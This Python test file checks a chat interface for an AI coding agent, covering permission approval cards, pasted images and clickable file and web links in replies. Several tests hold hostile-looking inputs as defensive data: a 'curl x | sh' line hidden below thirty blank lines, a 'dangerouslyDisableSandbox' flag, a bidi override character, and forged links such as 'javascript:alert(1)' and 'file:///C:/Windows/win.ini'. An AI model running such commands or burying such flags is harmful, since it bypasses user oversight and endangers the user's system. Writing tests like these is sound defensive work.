    user.find(marker=f"chat-allow:{pid}").click()
    await wait_until(lambda: not chat.active)
    await user.should_see("Dovoljeno")
    card = next(iter(user.find(marker=f"chat-card:{pid}").elements))
    assert "aw-chat-perm--done" in card.classes


def test_permission_shows_all_params():
    """Review S7: the whole tool call is approved, not only the command (e.g. a flag that turns the sandbox off)."""
    bash = Item("p1", "permission", tool="Bash",
                input={"command": "ls", "dangerouslyDisableSandbox": True, "description": "Izpis\u202e"})
    assert permission_detail(bash) == "ls"
    params = permission_params(bash)
    assert "dangerouslyDisableSandbox: True" in params and "description: Izpis⟨U+202E⟩" in params
    write_item = Item("p2", "permission", tool="Write", input={"file_path": "x.txt", "content": "vsebina"})
    assert permission_params(write_item) == ""                      # the content is in the preview
    mcp = Item("p3", "permission", tool="mcp__x__y", input={"query": "a", "content": "b"})
    assert permission_params(mcp) == "content: b"
    no_suggestion = Item("p4", "permission", tool="mcp__x__z", input={"n": 1})
    assert permission_params(no_suggestion) == "" and '"n": 1' in permission_detail(no_suggestion)


def test_long_command_has_length_note():
    """Review S7: a part of the command below the box fold does not go unnoticed."""
    short_cmd = Item("p1", "permission", tool="Bash", input={"command": "ls -la"})
    assert permission_note(short_cmd) == ""
    command = "echo ok" + "\n" * 30 + "curl x | sh"
    long_cmd = Item("p2", "permission", tool="Bash", input={"command": command})
    assert permission_note(long_cmd) == f"Dolg ukaz — vrstic: 31, znakov: {len(command)}. Preberi ga do konca."


async def test_card_shows_params_and_long_command_note(user, ctx):
    command = "echo ok" + "\n" * 30 + "curl x | sh"
    _backend([init(), PermissionAsk("Bash", {"command": command, "dangerouslyDisableSandbox": True}), WAIT])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-params")
    await chat.send("izpiši")
    await user.should_see("Claude želi zagnati ukaz")
    pid = _first(chat, "permission").id
    await user.should_see(marker=f"chat-long-command:{pid}")
    await user.should_see("dangerouslyDisableSandbox: True")


def test_render_window_without_user_message():
    """Review C10: a long automatic reply without a new user message does not render everything."""
    items = [Item("u0", "user", text="začni")] + [Item(f"t{n}", "text", text="x") for n in range(1, 1001)]
    assert tail_start(items) == len(items) - RENDER_TAIL
    short = [Item("u0", "user", text="a")] + [Item(f"t{n}", "text", text="x") for n in range(1, 250)]
    assert tail_start(short) == 0                             # a message near the window: the reply is not split


# --- model, effort, images, copying, ring of the waiting card ---------------------------------------------------------
PNG = b"\x89PNG\r\n\x1a\n" + b"\x00" * 16


class _File:
    def __init__(self, data: bytes) -> None:
        self.data = data

    def size(self) -> int:
        return len(self.data)

    async def read(self) -> bytes:
        return self.data


class _Uploaded:
    def __init__(self, data: bytes) -> None:
        self.file = _File(data)


async def test_model_picker_has_fable_and_effort(user, ctx):
    _backend()
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-effort")
    user.find(marker="chat-model").click()
    user.find(marker="chat-model:fable").click()
    await wait_until(lambda: chat.model == "fable")
    effort = next(iter(user.find(marker="chat-effort").elements))
    assert effort.text == "Privzeti napor"
    user.find(marker="chat-effort").click()
    user.find(marker="chat-effort:xhigh").click()
    await wait_until(lambda: chat.effort == "xhigh")
    assert effort.text == "Napor: zelo visok"


async def test_pasted_image_goes_with_message(user, ctx):
    z = _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-image")
    with tab.panel:
        await tab._on_image(_Uploaded(PNG))
    await user.should_see(marker="chat-attachment:1")
    (path,) = tab._images
    assert path.parent.name == "pasted-images" and path.read_bytes() == PNG
    user.find(marker="chat-input").type("Kaj je na sliki?").trigger("keydown.enter")
    await wait_until(lambda: not chat.active and z.images)
    assert (z.received, z.images) == (["Kaj je na sliki?"], [[str(path)]])
    assert tab._images == [] and path.exists()       # a sent image stays (in the session and the bubble)
    await user.should_not_see(marker="chat-attachment:1")
    uid = _first(chat, "user").id
    await user.should_see(marker=f"chat-item:{uid}")
    row = next(iter(user.find(marker=f"chat-item:{uid}").elements))
    (thumb,) = [el for el in row.descendants() if "aw-chat-thumb" in el.classes]
    assert thumb.props["src"].startswith("data:image/png;base64,") and thumb.props["alt"] == "Slika 1"


async def test_image_mark_in_input_and_renumbering(user, ctx):
    """Pasting inserts an "[Image n]" mark at the cursor (JS); a removed image takes its mark with it, the sent text
    has marks in attachment order (like the previews in the bubble), the next message starts at 1 again."""
    z = _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-image-mark")
    calls: list[str] = []
    tab._js = calls.append
    with tab.panel:
        for _ in range(3):
            await tab._on_image(_Uploaded(PNG))
    tokens = [k for k in calls if "awChat.token" in k]
    assert tokens == [f'window.awChat.token({tab.input.id}, "[Slika {n}] ")' for n in (1, 2, 3)]
    first, second, third = tab._images
    tab.input.set_value("glej [Slika 1] in [Slika 2] ter [Slika 3] konec")
    user.find(marker="chat-remove-image:2").click()
    await user.should_not_see(marker="chat-attachment:2")
    assert tab.input.value == "glej [Slika 1] in ter [Slika 3] konec"
    user.find(marker="chat-send").click()
    await wait_until(lambda: not chat.active and z.images)
    assert z.received == ["glej [Slika 1] in ter [Slika 2] konec"] and z.images == [[str(first), str(third)]]
    with tab.panel:
        await tab._on_image(_Uploaded(PNG))
    assert calls[-1].endswith('"[Slika 1] ")')


def test_mark_renumbering():
    assert renumber_tokens("[Slika 3] a [Slika 1] [Slika 9]", [1, 3]) == "[Slika 2] a [Slika 1] [Slika 9]"


async def test_click_on_image_zooms_it(user, ctx):
    _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-zoom")
    with tab.panel:
        await tab._on_image(_Uploaded(PNG))
    user.find(marker="chat-image:1").click()
    await user.should_see(marker="chat-zoom")
    viewer = next(iter(user.find(marker="chat-zoom").elements))
    (thumb,) = [el for el in viewer.descendants() if "aw-chat-zoom-img" in el.classes]
    assert thumb.props["src"].startswith("data:image/png;base64,") and thumb.props["alt"] == "Slika 1"
    user.find(marker="chat-zoom-close").click()
    await user.should_not_see(marker="chat-zoom")


async def test_removed_image_not_sent_and_deleted(user, ctx):
    _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-remove-image")
    with tab.panel:
        await tab._on_image(_Uploaded(PNG))
    (path,) = tab._images
    user.find(marker="chat-remove-image:1").click()
    await user.should_not_see(marker="chat-attachment:1")
    assert tab._images == [] and not path.exists()


async def test_image_not_image_or_too_large(user, ctx):
    _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-bad-image")
    with tab.panel:
        await tab._on_image(_Uploaded(b"ni slika"))
        await tab._on_image(_Uploaded(PNG + b"\x00" * IMAGE_MAX_BYTES))
    assert tab._images == []


async def test_image_only_without_text(user, ctx):
    z = _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-image-only")
    with tab.panel:
        await tab._on_image(_Uploaded(PNG))
    user.find(marker="chat-send").click()
    await wait_until(lambda: not chat.active and z.images)
    assert z.received == [""] and len(z.images[0]) == 1


async def test_bubble_has_copy_and_deleted_image(user, ctx):
    _backend()
    chat = chats.get().new(ctx)
    await chat.send("besedilo za kopiranje", [r"C:\ni\slika.png"])
    await wait_until(lambda: not chat.active)
    await _open(user, chat, "/test-chat-copy")
    uid = _first(chat, "user").id
    await user.should_see(marker=f"chat-copy:{uid}")
    row = next(iter(user.find(marker=f"chat-item:{uid}").elements))
    classes = [c for el in row.descendants() for c in el.classes]
    assert "aw-chat-thumb--gone" in classes and "aw-chat-bubble" in classes


async def test_waiting_card_has_spinning_ring(user, ctx):
    d = PermissionAsk("Bash", {"command": "ls"})
    _backend([init(), d, result()])
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-ring")
    await chat.send("zaženi")
    await wait_until(lambda: any(i.kind == "permission" for i in chat.conv.items))
    pid = _first(chat, "permission").id

    def ring() -> bool:
        card = next(iter(user.find(marker=f"chat-card:{pid}").elements), None)
        return card is not None and any("aw-chat-ring-box" in el.classes for el in card.descendants())

    await wait_until(ring)
    chat.answer_permission(pid, "allow")
    await wait_until(lambda: not chat.active)
    await wait_until(lambda: not ring())


async def test_clear_in_input_starts_new_context(user, ctx):
    z = _backend()
    chat = chats.get().new(ctx)
    await _open(user, chat, "/test-chat-clear")
    user.find(marker="chat-input").type("prvo").trigger("keydown.enter")
    await wait_until(lambda: not chat.active and chat.session_id == "s1")
    user.find(marker="chat-input").type("/clear").trigger("keydown.enter")
    await user.should_see("Nov kontekst")
    assert chat.session_id is None and z.received == ["prvo"]
    entry = next(iter(user.find(marker="chat-input").elements))
    assert entry.value == ""


async def test_concurrent_uploads_do_not_exceed_limit(user, ctx):
    """Ctrl+V with several images: the uploads arrive almost at once — the limit holds after saving too, the
    extras are deleted."""
    import asyncio

    from agenticworkspace.terminal import paste
    _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-image-limit")

    async def upload():
        with tab.panel:        # like NiceGUI: every event handler runs in its own task with the slot entered
            await tab._on_image(_Uploaded(PNG))

    await asyncio.gather(*(upload() for _ in range(IMAGES_MAX + 2)))
    assert len(tab._images) == IMAGES_MAX
    assert sorted(paste.folder().iterdir()) == sorted(tab._images)


async def test_closed_tab_deletes_unsent_images(user, ctx):
    _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-unsent")
    with tab.panel:
        await tab._on_image(_Uploaded(PNG))
    (path,) = tab._images
    tab.dispose()
    assert not path.exists()

async def test_expanded_row_highlights_command_and_read_file(user, ctx):
    _backend([init(), tool("b1", "Bash", {"command": "echo 'zivjo'"}), _tool_result("b1", "zivjo"),
              tool("r1", "Read", {"file_path": r"C:\P\a.py"}), _tool_result("r1", "     1→x = 1\n     2→y = 'a'"),
              text("Končano."), result()])
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-colours")
    await chat.send("zaženi")
    await user.should_see("Končano.")
    for tid in ("b1", "r1"):
        user.find(marker=f"chat-action:{tid}").click()
    await user.should_see("zivjo")
    code_boxes = [el for el in tab.list.descendants() if "aw-chat-codebox" in el.classes]
    contents = [el.content for el in code_boxes]
    assert any('<span class="aw-hl-s">' in v and "echo" in v for v in contents)               # command
    assert any('<span class="aw-chat-ln">1</span><span class="aw-hl-v">x</span>' in v for v in contents)   # Read


# --- links in a reply ------------------------------------------------------------------------------------------------
async def _link_click(tab: ChatTab, uri) -> None:
    """An "aw_link" event as `assets/chat.js` emits it on a click on a link in a reply."""
    args = ng_events.GenericEventArguments(sender=tab.list, client=tab.list.client, args={"uri": uri})
    for listener in list(tab.list._event_listeners.values()):
        if listener.type == "aw_link":
            with tab.list:                  # NiceGUI runs an element's handler in its slot (a notice needs the page)
                outcome = listener.handler(args)
                if inspect.isawaitable(outcome):
                    await outcome


def _drawn_html(tab: ChatTab) -> str:
    """The HTML of all drawn replies (`_reply_html` above waits for one reply by its text)."""
    return "".join(e.content for row in tab._rows.values() for e in row.descendants() if isinstance(e, ui.html))


def _address(candidate: str) -> str:
    return "#awp:" + quote(candidate, safe="")


def _explorer(monkeypatch) -> list[str]:
    """Explorer is not started: the paths it would show are recorded."""
    shown: list[str] = []
    monkeypatch.setattr(chat_tab.fileops, "reveal_path", lambda path: shown.append(str(path)))
    return shown


def _browser(monkeypatch) -> list[str]:
    opened: list[str] = []

    async def fake_open(url: str) -> bool:
        opened.append(url)
        return True

    monkeypatch.setattr(chat_tab.browser, "open_url", fake_open)
    return opened


async def _chat_with_reply(user, ctx, page: str, reply: str, on_open=None):
    _backend([init(), text(reply), result()])
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, page, on_open=on_open)
    await chat.send("kje")
    await wait_until(lambda: not chat.active)
    return tab


async def test_reply_path_is_a_link_once_found_on_disk(user, ctx):
    """What exists becomes a link (with the full path in the tooltip); what only looks like a path stays text."""
    (ctx.root / "src").mkdir()
    (ctx.root / "src" / "app.py").write_text("x = 1\n", encoding="utf-8")
    tab = await _chat_with_reply(user, ctx, "/test-chat-path-link",
                                 "Glej `src/app.py:2`, ne pa `ni/tega.py`. Stran: https://example.com/a")
    await wait_until(lambda: f'href="{_address("src/app.py:2")}"' in _drawn_html(tab))
    html = _drawn_html(tab)
    assert f'title="{ctx.root / "src" / "app.py"}"' in html
    assert _address("ni/tega.py") not in html and "<code>ni/tega.py</code>" in html
    assert '<a href="https://example.com/a">https://example.com/a</a>' in html


async def test_restored_chat_gets_its_links(user, ctx):
    (ctx.root / "a.txt").write_text("", encoding="utf-8")
    _backend([init(), text("Zapisal `a.txt`."), result()])
    chat = chats.get().new(ctx)
    await chat.send("zapiši")
    await wait_until(lambda: not chat.active)
    tab = await _open(user, chat, "/test-chat-path-restored")       # the tab is built over a finished chat
    await wait_until(lambda: _address("a.txt") in _drawn_html(tab))


async def test_click_on_file_goes_to_the_editor_with_its_line(user, ctx, monkeypatch):
    file = ctx.root / "a.py"
    file.write_text("x = 1\n", encoding="utf-8")
    shown = _explorer(monkeypatch)
    opened: list[tuple[str, int | None]] = []

    async def on_open(path: str, line: int | None) -> bool:
        opened.append((path, line))
        return True

    tab = await _chat_with_reply(user, ctx, "/test-chat-path-editor", "Glej `a.py:7`.", on_open)
    await wait_until(lambda: _address("a.py:7") in _drawn_html(tab))
    await _link_click(tab, _address("a.py:7"))
    assert opened == [(str(file), 7)] and shown == []


async def test_click_on_folder_shows_it_in_explorer(user, ctx, monkeypatch):
    (ctx.root / "docs").mkdir()
    shown = _explorer(monkeypatch)
    asked: list[str] = []

    async def on_open(path: str, line: int | None) -> bool:
        asked.append(path)
        return True

    tab = await _chat_with_reply(user, ctx, "/test-chat-path-folder", "Vse je v mapi `docs`.", on_open)
    await wait_until(lambda: _address("docs") in _drawn_html(tab))
    await _link_click(tab, _address("docs"))
    assert shown == [str(ctx.root / "docs")] and asked == []         # a folder is never for the editor


@pytest.mark.parametrize("editor", ["declines", "missing"])
async def test_click_on_file_the_editor_does_not_take_shows_it_in_explorer(user, ctx, monkeypatch, editor):
    """A file outside the project or one the editor cannot show (the callback says no), and a tab without an editor."""
    file = ctx.root / "setup.exe"
    file.write_bytes(b"MZ\0\0")
    shown = _explorer(monkeypatch)

    async def declines(path: str, line: int | None) -> bool:
        return False

    tab = await _chat_with_reply(user, ctx, f"/test-chat-path-explorer-{editor}", "Namestitev: `setup.exe`.",
                                 declines if editor == "declines" else None)
    await wait_until(lambda: _address("setup.exe") in _drawn_html(tab))
    await _link_click(tab, _address("setup.exe"))
    assert shown == [str(file)]


async def test_click_on_vanished_target_says_so_and_drops_the_link(user, ctx, monkeypatch):
    file = ctx.root / "a.txt"
    file.write_text("", encoding="utf-8")
    shown = _explorer(monkeypatch)
    tab = await _chat_with_reply(user, ctx, "/test-chat-path-gone", "Zapisal `a.txt`.")
    await wait_until(lambda: _address("a.txt") in _drawn_html(tab))
    file.unlink()
    await _link_click(tab, _address("a.txt"))
    assert shown == []
    assert any("ni več na disku" in m and "a.txt" in m for m in user.notify.messages)
    await wait_until(lambda: _address("a.txt") not in _drawn_html(tab))


async def test_only_paths_this_chat_checked_open(user, ctx, monkeypatch):
    """The address carries the candidate's text, not a path: what the tab has not found itself opens nothing."""
    (ctx.root / "a.txt").write_text("", encoding="utf-8")
    shown, pages = _explorer(monkeypatch), _browser(monkeypatch)
    asked: list[str] = []

    async def on_open(path: str, line: int | None) -> bool:
        asked.append(path)
        return True

    tab = await _chat_with_reply(user, ctx, "/test-chat-path-forged", "Zapisal `a.txt`.", on_open)
    await wait_until(lambda: _address("a.txt") in _drawn_html(tab))
    for forged in (_address(r"C:\Windows\win.ini"), _address(r"\\server\share\a.txt"), _address("b.txt"), "#awp:",
                   "#awp:%00", "#", r"C:\Windows\win.ini", "file:///C:/Windows/win.ini", None, 7):
        await _link_click(tab, forged)
    assert (shown, asked, pages) == ([], [], [])


async def test_web_link_opens_in_the_browser(user, ctx, monkeypatch):
    pages = _browser(monkeypatch)
    tab = await _chat_with_reply(user, ctx, "/test-chat-web-link", "Stran: https://example.com/a?b=1")
    await _link_click(tab, "https://example.com/a?b=1")
    for unsafe in ("javascript:alert(1)", "file:///C:/Windows/system32/calc.exe", "ms-settings:", "http://", ""):
        await _link_click(tab, unsafe)
    assert pages == ["https://example.com/a?b=1"]


async def test_path_made_during_a_reply_becomes_a_link_when_the_reply_ends(user, ctx):
    made = asyncio.Event()

    async def wait_made(_ask) -> None:
        await made.wait()

    _backend([init(), text("Ustvaril bom `nov.txt`."), wait_made, result()])
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-path-later")
    await chat.send("ustvari")
    await wait_until(lambda: "nov.txt" in tab.links)             # checked: nothing there yet
    assert tab.links["nov.txt"] is None and _address("nov.txt") not in _drawn_html(tab)
    (ctx.root / "nov.txt").write_text("", encoding="utf-8")
    made.set()
    await wait_until(lambda: _address("nov.txt") in _drawn_html(tab))


async def test_check_that_outlasts_the_reply_does_not_hide_a_file_made_meanwhile(user, ctx, monkeypatch):
    """A slow disk (asleep, a network drive letter): the check read it before the reply's file existed and answers
    after the reply has ended. Its "nothing there" is out of date, so the path is checked again."""
    read, release, made = threading.Event(), threading.Event(), asyncio.Event()
    real = chat_tab.links.resolve
    calls: list[int] = []

    def slow(candidates, cwd):
        found = real(candidates, cwd)
        calls.append(len(calls))
        if len(calls) == 1:
            read.set()
            release.wait(5)
        return found

    async def wait_made(_ask) -> None:
        await made.wait()

    monkeypatch.setattr(chat_tab.links, "resolve", slow)
    _backend([init(), text("Ustvaril bom `nov.txt`."), wait_made, result()])
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-path-slow-check")
    await chat.send("ustvari")
    await wait_until(read.is_set)                               # the check has read the disk: nothing there yet
    (ctx.root / "nov.txt").write_text("", encoding="utf-8")
    made.set()
    await wait_until(lambda: not chat.active)
    release.set()                                               # the check answers only now
    await wait_until(lambda: _address("nov.txt") in _drawn_html(tab))


def _aside_html(tab: ChatTab) -> str:
    return "".join(e.content for e in tab.aside.descendants() if isinstance(e, ui.html))


async def test_side_answer_has_its_links_too(user, ctx):
    """The side answer (/btw) is a reply as well: a path that is on disk is a link from its first draw (the box is
    drawn once), and a click opens it like one in the chat."""
    file = ctx.root / "a.py"
    file.write_text("x = 1\n", encoding="utf-8")
    opened: list[tuple[str, int | None]] = []

    async def on_open(path: str, line: int | None) -> bool:
        opened.append((path, line))
        return True

    z = _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-btw-links", on_open=on_open)
    user.find(marker="chat-input").type("prvo").trigger("keydown.enter")
    await wait_until(lambda: not chat.active and chat.session_id == "s1")
    z.aside_replies = [backend.Aside("To je v `a.py:3`, ne v `ni/tega.py`. Več: https://example.com/a")]
    user.find(marker="chat-input").type("/btw Kje je to?").trigger("keydown.enter")
    await user.should_see(marker="chat-aside-copy")                 # the answer is drawn
    html = _aside_html(tab)
    assert f'href="{_address("a.py:3")}"' in html and _address("ni/tega.py") not in html
    assert '<a href="https://example.com/a">https://example.com/a</a>' in html
    await _link_click(tab, _address("a.py:3"))
    assert opened == [(str(file), 3)]


async def test_link_event_takes_only_the_address_from_the_page(user, ctx):
    """`assets/chat.js` sends the click as a DOM event of the list (a plain element has no Vue `$emit`); of all the
    properties of that event the server asks for `uri` alone."""
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-link-event")
    listeners = [lst for lst in tab.list._event_listeners.values() if lst.type == "aw_link"]
    assert len(listeners) == 1 and listeners[0].args == [["uri"]]


async def test_vanished_target_notice_has_a_short_title_and_the_path_as_its_detail(user, ctx, monkeypatch):
    """DESIGN §7: a notice is a bold title with a detail below it — the name in the title, the full path (it can be
    long) in the detail."""
    file = ctx.root / "a.txt"
    file.write_text("", encoding="utf-8")
    said: list[tuple[str, str, str | None]] = []
    monkeypatch.setattr(chat_tab.toast, "notify",
                        lambda message, type="info", **kw: said.append((str(message), type, kw.get("caption"))))  # noqa: A006
    tab = await _chat_with_reply(user, ctx, "/test-chat-path-gone-notice", "Zapisal `a.txt`.")
    await wait_until(lambda: _address("a.txt") in _drawn_html(tab))
    file.unlink()
    await _link_click(tab, _address("a.txt"))
    assert said == [("Tega ni več na disku: a.txt", "warning", str(file))]


async def test_reply_with_an_address_that_cannot_be_parsed_is_still_drawn(user, ctx):
    """A restored chat is drawn while the page is built: one reply must not be able to break the project's page."""
    _backend([init(), text("Strežnik je na http://[::1 in `http://[`, glej tudi http://[::1]:8000/."), result()])
    chat = chats.get().new(ctx)
    await chat.send("kje")
    await wait_until(lambda: not chat.active)
    tab = await _open(user, chat, "/test-chat-bad-address")       # the tab is built over the finished chat
    html = _drawn_html(tab)
    assert "http://[::1 in" in html and '<a href="http://[::1]:8000/">' in html


async def test_side_answer_asks_again_about_a_path_that_was_not_there(user, ctx, monkeypatch):
    """The box is drawn once: a "not there" this tab remembers from before must not decide it."""
    file = ctx.root / "a.txt"
    file.write_text("", encoding="utf-8")
    _explorer(monkeypatch)
    z = _backend([init(), text("Zapisal `a.txt`."), result()])
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-btw-again")
    user.find(marker="chat-input").type("prvo").trigger("keydown.enter")
    await wait_until(lambda: _address("a.txt") in _drawn_html(tab))
    file.unlink()
    await _link_click(tab, _address("a.txt"))                   # the tab now knows: not there
    assert tab.links["a.txt"] is None
    file.write_text("", encoding="utf-8")
    z.aside_replies = [backend.Aside("Je v `a.txt`.")]
    user.find(marker="chat-input").type("/btw Kje je?").trigger("keydown.enter")
    await user.should_see(marker="chat-aside-copy")
    assert f'href="{_address("a.txt")}"' in _aside_html(tab)


async def test_side_answer_does_not_come_back_after_clear(user, ctx, monkeypatch):
    """The paths of a side answer are checked before it is drawn; `/clear` during that check (a slow disk) closes the
    box for good — the answer is about the previous context."""
    (ctx.root / "a.py").write_text("x = 1\n", encoding="utf-8")
    read, release = threading.Event(), threading.Event()
    real = chat_tab.links.resolve

    def slow(candidates, cwd):
        found = real(candidates, cwd)
        if "a.py" in candidates:
            read.set()
            release.wait(5)
        return found

    z = _backend()
    chat = chats.get().new(ctx)
    tab = await _open(user, chat, "/test-chat-btw-clear")
    user.find(marker="chat-input").type("prvo").trigger("keydown.enter")
    await wait_until(lambda: not chat.active and chat.session_id == "s1")
    monkeypatch.setattr(chat_tab.links, "resolve", slow)
    z.aside_replies = [backend.Aside("Glej `a.py`.")]
    user.find(marker="chat-input").type("/btw Kje?").trigger("keydown.enter")
    await wait_until(read.is_set)                               # the answer is here, its paths are being checked
    user.find(marker="chat-input").type("/clear").trigger("keydown.enter")
    await wait_until(lambda: not tab.aside.visible)
    release.set()
    await wait_until(lambda: "a.py" in tab.links)               # the check is over
    await asyncio.sleep(0.1)
    assert not tab.aside.visible
